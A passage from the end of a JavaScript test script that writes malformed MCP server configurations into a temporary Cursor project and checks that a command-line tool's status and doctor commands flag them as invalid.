		for (const payload of [
			{ mcpServers: { 'improvement-backlog': { command: 'node', args: ['wrong.js'] } } },
			{ mcpServers: ['improvement-backlog'] },
		]) {
			fs.writeFileSync(path.join(malDir, '.cursor', 'mcp.json'), JSON.stringify(payload));
			const malSt = runUser(['cursor', '--project', malDir, '--status']);
			assert(malSt.status === 0 && malSt.stdout.includes('(+mcp?)'), `IC-356 expected (+mcp?) in status for ${JSON.stringify(payload)}, got: ${malSt.stdout}`);
			const malDoc = runUser(['--doctor', '--project', malDir, '--json']);
			const malDocJson = JSON.parse(malDoc.stdout);
			assert(malDoc.status === 1 && malDocJson.ok === false && malDocJson.mcp?.invalidHarnesses?.includes('cursor'), `IC-356 expected doctor failure on malformed +mcp? ${JSON.stringify(payload)}, got: ${malDoc.stdout}`);
		}
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

console.log(`BEHAVIORAL EVALS: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
